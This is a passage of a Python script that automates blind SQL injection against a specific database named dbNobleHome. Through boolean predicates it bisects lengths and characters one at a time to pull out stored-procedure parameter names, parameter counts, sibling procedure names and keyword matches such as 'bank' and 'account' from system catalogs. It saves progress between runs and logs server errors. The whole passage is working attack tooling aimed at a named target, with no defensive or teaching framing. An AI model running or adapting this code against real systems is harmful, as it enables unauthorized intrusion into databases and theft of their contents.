        f += " AND name>N'" + prev.replace("'", "''") + "'"
    return f

def phase_param_names(tbl):
    o = state['obj'].get(tbl) or {}
    tk = TKEY[tbl]
    if not o.get('type_sp') or not o.get('pcnt'):
        return
    pc = o.get('pcnts') or {}
    if pc.get('gt1') is not True:
        return
    pn = o.setdefault('pnames', {})
    lst = pn.setdefault('list', [])
    for idx in range(len(lst), 3):
        prev = lst[-1]['name'] if lst else None
        if prev is not None:
            kex = 'ex%d' % idx
            if kex not in pn:
                r = q("(SELECT COUNT(*) FROM [dbNobleHome].sys.parameters WHERE " + _rest_f(o, prev) + ")>0",
                      'PNEX_%s_%d' % (tk, idx), pn, kex)
                print('PNEX %s idx=%d=%s' % (tbl, idx, r))
                sys.stdout.flush()
                if r is None:
                    return
            if not pn.get(kex):
                break
        filt = _rest_f(o, prev)
        # length bisection
        st = pn.get('lenstate') or {}
        lo = st.get('lo', 1); hi = st.get('hi', 48)
        while lo < hi:
            mid = (lo + hi) // 2
            key = 'le_%d' % mid
            pred = "(SELECT LEN(MIN(name)) FROM [dbNobleHome].sys.parameters WHERE " + filt + ")<=%d" % mid
            r = q(pred, 'PNLEN_%s_%d_%d' % (tk, idx, mid), pn, key)
            if r is None:
                return
            if r: hi = mid
            else: lo = mid + 1
            pn['lenstate'] = {'lo': lo, 'hi': hi}
            save_state()
        pn['lenstate'] = {}
        L = lo
        if L <= 0 or L > 48:
            print('PNLEN %s idx=%d bad=%d' % (tbl, idx, L)); break
        print('PNLEN %s idx=%d=%d' % (tbl, idx, L))
        sys.stdout.flush()
        item = {'len': L, 'chars': pn.get('ch%d' % idx) or {}}
        pn['ch%d' % idx] = item['chars']
        ch = item['chars']
        for pos in range(1, L + 1):
            if str(pos) in ch:
                continue
            lo2, hi2 = 32, 126
            while lo2 < hi2:
                mid2 = (lo2 + hi2) // 2
                pred = "(SELECT COUNT(*) FROM [dbNobleHome].sys.parameters WHERE " + filt + " AND ASCII(SUBSTRING(name,%d,1))<=%d)>0" % (pos, mid2)
                r = q(pred, 'PNASC_%s_%d_%d_%d' % (tk, idx, pos, mid2), ch, 'asc_%d_%d' % (pos, mid2))
                if r is None:
                    return
                if r: hi2 = mid2
                else: lo2 = mid2 + 1
            ch[str(pos)] = lo2
            save_state()
            print('PNCHAR %s idx=%d pos=%d asc=%d' % (tbl, idx, pos, lo2))
            sys.stdout.flush()
        s = ''.join(chr(ch[str(p)]) for p in range(1, L + 1))
        if 'ver%d' % idx not in pn:
            r = q("(SELECT COUNT(*) FROM [dbNobleHome].sys.parameters WHERE object_id=" + oid_expr(o) + " AND name=N'" + s.replace("'", "''") + "')>0",
                  'PNVER_%s_%d' % (tk, idx), pn, 'ver%d' % idx)
            print('PNNAME %s idx=%d %s ver=%s' % (tbl, idx, s, r))
            sys.stdout.flush()
        if pn.get('ver%d' % idx):
            lst.append({'name': s, 'len': L})
            save_state()
        else:
            print('PNNAME %s idx=%d verify_failed' % (tbl, idx))
            break


def phase_caller_second(tbl):
    o = state['obj'].get(tbl) or {}
    tk = TKEY[tbl]
    if not o.get('name_ok'):
        return
    nm = o.get('name') or ''
    sec = state.setdefault('caller', {})
    if 'exists' not in sec:
        pred = "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE definition LIKE N'%" + nm + "%' AND object_id<>" + oid_expr(o) + ")>0"
        r = q(pred, 'CALLER_' + tk, sec, 'exists')
        print('CALLER %s %s=%s' % (tbl, nm, r))
        sys.stdout.flush()
    m = state.setdefault('multi', {})
    if tbl not in m:
        r = q(p_multi(tbl), 'MULTI_' + tk, m, tbl)
        print('MULTI %s=%s' % (tbl, r))
        sys.stdout.flush()
    if m.get(tbl) is True:
        second = state.setdefault('second', {})
        if 'i2_exists' not in second:
            pred = "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE definition LIKE N'%" + tbl + "%' AND object_id>" + oid_expr(o) + ")>0"
            r = q(pred, 'I2EX_' + tk, second, 'i2_exists')
            print('I2EX %s=%s' % (tbl, r))
            sys.stdout.flush()


def is_done_19463():
    o = state['obj'].get('agency_saler_customer_interests') or {}
    if not o.get('name_ok'):
        return False
    pc = o.get('pcnts') or {}
    if 'gt1' not in pc:
        return False
    if pc.get('gt1') is True:
        pn = o.get('pnames') or {}
        # finished if last existence check false or >=2 extra names or 3 extracted
        if len(pn.get('list') or []) < 3 and pn.get('ex%d' % len(pn.get('list') or [])) is not False:
            if len(pn.get('list') or []) < 3:
                return False
    if 'agency_saler_customer_interests' not in (state.get('multi') or {}):
        return False
    if (state.get('caller') or {}).get('exists') is None:
        return False
    return True



# ================= intent 20348 phases =================
TBL = 'agency_saler_customer_interests'
OID = 816057993
CHARS = '0123456789@_ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz'


def _o():
    o = state['obj'].setdefault(TBL, {})
    o.setdefault('oid', OID)
    return o


def err_tags():
    return set(e.get('tag') for e in state.get('err500', []) if isinstance(e, dict))


def err_tags_run():
    return set(e.get('tag') for e in state.get('err500', []) if isinstance(e, dict) and e.get('run') == RUN_SEQ)


def phase_defkw2():
    o = _o()
    dk = o.setdefault('defkw2', {})
    for kw in ['update', 'rate', 'commission', 'amount', 'account', 'bank']:
        if kw in dk and dk[kw] is not None:
            continue
        tag = 'DKW2_' + kw
        if tag in err_tags():
            dk[kw] = None; save_state(); continue
        pred = "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%%s%%')>0" % (OID, kw)
        r = q(pred, tag, dk, kw)
        print('DKW2 %s=%s plen=%d' % (kw, r, len(pred))); sys.stdout.flush()
        if r is None:
            print('PROBE_ERR_SKIP tag=%s' % tag); sys.stdout.flush()
            return


def phase_caller2():
    c = state.setdefault('caller2', {})
    if c.get('exists') is not None:
        return
    pred = "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE definition LIKE N'%sp_app_saler_customer_get%' AND object_id<>" + str(OID) + ")>0"
    r = q(pred, 'CALLER2_A', c, 'exists')
    print('CALLER2 exists=%s plen=%d' % (r, len(pred))); sys.stdout.flush()
    if r is None:
        print('CALLER2_ERR exit phase'); sys.stdout.flush()
        return


def phase_pcnt_exact():
    o = _o()
    if 'pcnt_exact' in o:
        return
    st = o.setdefault('pcnt_exact_st', {'lo': 4, 'hi': 64})
    lo, hi = st['lo'], st['hi']
    while hi - lo > 1:
        mid = (lo + hi) // 2
        key = 'p%d' % mid
        if key not in st:
            pred = "(SELECT COUNT(*) FROM [dbNobleHome].sys.parameters WHERE object_id=%d)>%d" % (OID, mid)
            r = q(pred, 'PCNTX_%d' % mid, st, key)
            print('PCNTX >%d=%s' % (mid, r)); sys.stdout.flush()
            if r is None:
                raise StopRun('ERRP')
        if st[key]:
            lo = mid
        else:
            hi = mid
        st['lo'] = lo; st['hi'] = hi
        save_state()
    o['pcnt_exact'] = hi
    save_state()
    print('PCNT_EXACT=%d' % hi); sys.stdout.flush()


def _pn_filt(prev=None):
    f = "object_id=%d AND name<>N'@userId'" % OID
    if prev is not None:
        f += " AND name>N'" + prev.replace("'", "''") + "'"
    return f


def phase_pn_scalar():
    """Extract remaining parameter name(s) via scalar MIN(name) predicates."""
    o = _o()
    pn = o.setdefault('pn2', {})
    if pn.get('stop'):
        return
    lst = pn.setdefault('list', [])
    # allow up to 2 extra names
    while len(lst) < 2:
        cur = pn.get('cur')
        if cur is None:
            prev = lst[-1]['name'] if lst else None
            cur = {'prev': prev, 'len': o.get('pn_len_known', 15) if prev is None else None,
                   'pos': 1, 'lo': 0, 'hi': len(CHARS) - 1, 'chars': {}}
            pn['cur'] = cur
            save_state()
        prev = cur.get('prev')
        filt = _pn_filt(prev)
        # existence gate for 2nd+ names
        if prev is not None and ('ex%d' % len(lst)) not in pn:
            r = q("(SELECT COUNT(*) FROM [dbNobleHome].sys.parameters WHERE %s)>0" % filt,
                  'PN2EX_%d' % len(lst), pn, 'ex%d' % len(lst))
            print('PN2EX idx=%d=%s' % (len(lst), r)); sys.stdout.flush()
            if r is None:
                raise StopRun('ERRP')
        if prev is not None and not pn.get('ex%d' % len(lst)):
            pn['stop'] = True; save_state(); print('PN2_STOP no more rows'); return
        # length bisection (only if unknown)
        if cur.get('len') is None:
            lk = 'LSTAT'
            if lk not in cur:
                cur[lk] = {'lo': 1, 'hi': 48}
            ls = cur[lk]
            while ls['hi'] - ls['lo'] > 1:
                mid = (ls['lo'] + ls['hi']) // 2
                key = 'L%d' % mid
                if key not in ls:
                    pred = "(SELECT LEN(MIN(name)) FROM [dbNobleHome].sys.parameters WHERE %s)<=%d" % (filt, mid)
                    r = q(pred, 'PN2L_%d_%d' % (len(lst), mid), ls, key)
                    print('PN2L idx=%d <=%d=%s' % (len(lst), mid, r)); sys.stdout.flush()
                    if r is None:
                        raise StopRun('ERRP')
                if ls[key]:
                    ls['hi'] = mid
                else:
                    ls['lo'] = mid
                save_state()
            cur['len'] = ls['hi']
            save_state()
            print('PN2LEN idx=%d=%d' % (len(lst), cur['len'])); sys.stdout.flush()
        L = cur['len']
        # character bisection over CHARS (ASCII order)
        while cur['pos'] <= L:
            pos = cur['pos']
            lo = cur.get('lo', 0); hi = cur.get('hi', len(CHARS) - 1)
            if lo >= hi:
                cur['chars'][str(pos)] = lo
                cur['pos'] = pos + 1
                cur['lo'] = 0; cur['hi'] = len(CHARS) - 1
                save_state()
                continue
            mid = (lo + hi) // 2
            key = 'a%d_%d' % (pos, mid)
            if key not in cur['chars']:
                pred = "(SELECT ASCII(SUBSTRING(MIN(name),%d,1)) FROM [dbNobleHome].sys.parameters WHERE %s)<=%d" % (pos, filt, ord(CHARS[mid]))
                r = q(pred, 'PN2A_%d_%d_%d' % (len(lst), pos, ord(CHARS[mid])), cur['chars'], key)
                print('PN2A idx=%d pos=%d <=%d(%s) r=%s' % (len(lst), pos, ord(CHARS[mid]), CHARS[mid], r)); sys.stdout.flush()
                if r is None:
                    raise StopRun('ERRP')
            if cur['chars'][key]:
                hi = mid
            else:
                lo = mid + 1
            cur['lo'] = lo; cur['hi'] = hi
            save_state()
        s = ''.join(CHARS[cur['chars'][str(p)]] for p in range(1, L + 1))
        vkey = 'ver_%d' % len(lst)
        if vkey not in pn:
            pred = "(SELECT COUNT(*) FROM [dbNobleHome].sys.parameters WHERE object_id=%d AND name=N'%s')>0" % (OID, s.replace("'", "''"))
            r = q(pred, 'PN2V_%d' % len(lst), pn, vkey)
            print('PN2VERIFY idx=%d name=%s r=%s' % (len(lst), s, r)); sys.stdout.flush()
            if r is None:
                raise StopRun('ERRP')
        if pn.get(vkey):
            lst.append({'name': s, 'len': L})
            pn['cur'] = None
            save_state()
            continue
        pn['stop'] = True
        save_state()
        return


def phase_sec2():
    """Second object referencing table agency_saler_customer_interests."""
    sec = state.setdefault('sec2', {})
    if sec.get('done'):
        return
    if 'dep' not in sec:
        pred = "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_expression_dependencies WHERE referenced_entity_name LIKE N'%agency_saler%' AND referencing_id<>816057993)>0"
        r = q(pred, 'DEP2_A', sec, 'dep')
        print('SEC2 dep=%s plen=%d' % (r, len(pred))); sys.stdout.flush()
        if r is None:
            raise StopRun('ERRP')
    # try sibling SP name via sys.procedures LIKE
    if 'sib_like' not in sec:
        pred = "(SELECT COUNT(*) FROM [dbNobleHome].sys.procedures WHERE name LIKE N'sp[_]app[_]saler%' AND name<>N'sp_app_saler_customer_get')>0"
        r = q(pred, 'SIB_A', sec, 'sib_like')
        print('SIB like=%s plen=%d' % (r, len(pred))); sys.stdout.flush()
        if r is None:
            raise StopRun('ERRP')
    if sec.get('sib_like'):
        # extract MIN(name) of sibling procs
        lst2 = sec.setdefault('sib_names', [])
        if len(lst2) < 1:
            cur = sec.get('sib_cur')
            filt = "name LIKE N'sp[_]app[_]saler%' AND name<>N'sp_app_saler_customer_get'"
            if lst2:
                filt += " AND name>N'" + lst2[-1].replace("'", "''") + "'"
            if cur is None:
                cur = {'len': None, 'pos': 1, 'lo': 0, 'hi': len(CHARS) - 1, 'chars': {}}
                sec['sib_cur'] = cur
                save_state()
            if cur.get('len') is None:
                ls = cur.setdefault('LSTAT', {'lo': 1, 'hi': 64})
                while ls['hi'] - ls['lo'] > 1:
                    mid = (ls['lo'] + ls['hi']) // 2
                    key = 'L%d' % mid
                    if key not in ls:
                        pred = "(SELECT LEN(MIN(name)) FROM [dbNobleHome].sys.procedures WHERE %s)<=%d" % (filt, mid)
                        r = q(pred, 'SIBL_%d' % mid, ls, key)
                        print('SIBL <=%d=%s' % (mid, r)); sys.stdout.flush()
                        if r is None:
                            raise StopRun('ERRP')
                    if ls[key]:
                        ls['hi'] = mid
                    else:
                        ls['lo'] = mid
                    save_state()
                cur['len'] = ls['hi']
                save_state()
                print('SIBLEN=%d' % cur['len']); sys.stdout.flush()
            L = cur['len']
            while cur['pos'] <= L:
                pos = cur['pos']
                lo = cur.get('lo', 0); hi = cur.get('hi', len(CHARS) - 1)
                if lo >= hi:
                    cur['chars'][str(pos)] = lo
                    cur['pos'] = pos + 1
                    cur['lo'] = 0; cur['hi'] = len(CHARS) - 1
                    save_state()
                    continue
                mid = (lo + hi) // 2
                key = 'a%d_%d' % (pos, mid)
                if key not in cur['chars']:
                    pred = "(SELECT ASCII(SUBSTRING(MIN(name),%d,1)) FROM [dbNobleHome].sys.procedures WHERE %s)<=%d" % (pos, filt, ord(CHARS[mid]))
                    r = q(pred, 'SIBA_%d_%d' % (pos, ord(CHARS[mid])), cur['chars'], key)
                    print('SIBA pos=%d <=%d(%s) r=%s' % (pos, ord(CHARS[mid]), CHARS[mid], r)); sys.stdout.flush()
                    if r is None:
                        raise StopRun('ERRP')
                if cur['chars'][key]:
                    hi = mid
                else:
                    lo = mid + 1
                cur['lo'] = lo; cur['hi'] = hi
                save_state()
            s = ''.join(CHARS[cur['chars'][str(p)]] for p in range(1, L + 1))
            if 'sib_ver' not in sec:
                pred = "(SELECT COUNT(*) FROM [dbNobleHome].sys.procedures WHERE name=N'%s')>0" % s.replace("'", "''")
                r = q(pred, 'SIBV', sec, 'sib_ver')
                print('SIBVERIFY name=%s r=%s' % (s, r)); sys.stdout.flush()
                if r is None:
                    raise StopRun('ERRP')
            if sec.get('sib_ver'):
                lst2.append(s)
                sec['sib_cur'] = None
                save_state()
                print('SIB_NAME=%s' % s); sys.stdout.flush()
                # type check
                sec['sib_name'] = s
            else:
                sec['sib_stop'] = True
                save_state()
    if sec.get('sib_name'):
        nm = sec['sib_name']
        for typ, tbl in [('sp', 'sys.procedures')]:
            k = 't_sp'
            if sec.get(k) is None:
                pred = "(SELECT COUNT(*) FROM [dbNobleHome].%s WHERE name=N'%s')>0" % (tbl, nm)
                r = q(pred, 'SIBT_SP', sec, k)
                print('SIB type sp=%s' % r); sys.stdout.flush()
                if r is None:
                    raise StopRun('ERRP')
        # params existence + count via OBJECT_ID inline (short enough)
        if sec.get('p_exists') is None:
            pred = "(SELECT COUNT(*) FROM [dbNobleHome].sys.parameters WHERE object_id=OBJECT_ID(N'dbNobleHome..%s'))>0" % nm
            if len(pred) > 180:
                print('SIB_PARAM_PRED_LONG len=%d' % len(pred)); sys.stdout.flush()
            else:
                r = q(pred, 'SIBP_A', sec, 'p_exists')
                print('SIB params exists=%s plen=%d' % (r, len(pred))); sys.stdout.flush()
                if r is None:
                    raise StopRun('ERRP')
        # defkw via full-table LIKE co-occurrence with name (only 3 words)
        for kw in ['insert', 'update', 'interest']:
            k = 'dkw_' + kw
            if sec.get(k) is not None:
                continue
            pred = "(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE definition LIKE N'%%%s%%' AND definition LIKE N'%%%s%%')>0" % (kw, nm)
            if len(pred) > 180:
                print('SIB_DKW_LONG kw=%s len=%d' % (kw, len(pred))); sys.stdout.flush()
                continue
            r = q(pred, 'SIBDKW_' + kw, sec, k)
            print('SIB dkw %s=%s' % (kw, r)); sys.stdout.flush()
            if r is None:
                raise StopRun('ERRP')
    sec['done'] = True
    save_state()


def is_done_now():
    o = _o()
    if 'pcnt_exact' not in o:
        return False
    pn = o.get('pn2') or {}
    if len(pn.get('list') or []) < 1:
        return False
    return True


stop_reason = None
try:
    phase_gate()
    phase_defkw2()
    phase_caller2()
    phase_pcnt_exact()
    phase_pn_scalar()
    phase_sec2()
except StopRun as sr:
    stop_reason = sr.reason
except Exception as e:
    import traceback
    traceback.print_exc()
    stop_reason = 'EXC:' + type(e).__name__

o = _o()
summary = {
    'run_seq': RUN_SEQ,
    'n': N,
    'stop': stop_reason,
    'gate': state.get('gate'),
    'defkw2': o.get('defkw2'),
    'caller2': state.get('caller2'),
    'pcnt_exact': o.get('pcnt_exact'),
    'pn2': {'list': (o.get('pn2') or {}).get('list'), 'stop': (o.get('pn2') or {}).get('stop'),
            'cur': (o.get('pn2') or {}).get('cur')},
    'sec2': state.get('sec2'),
    'err500': len(state.get('err500', [])),
}
print('SUMMARY ' + json.dumps(summary, ensure_ascii=False))
print('ALL_DONE=%s' % is_done_now())
print('DONE')
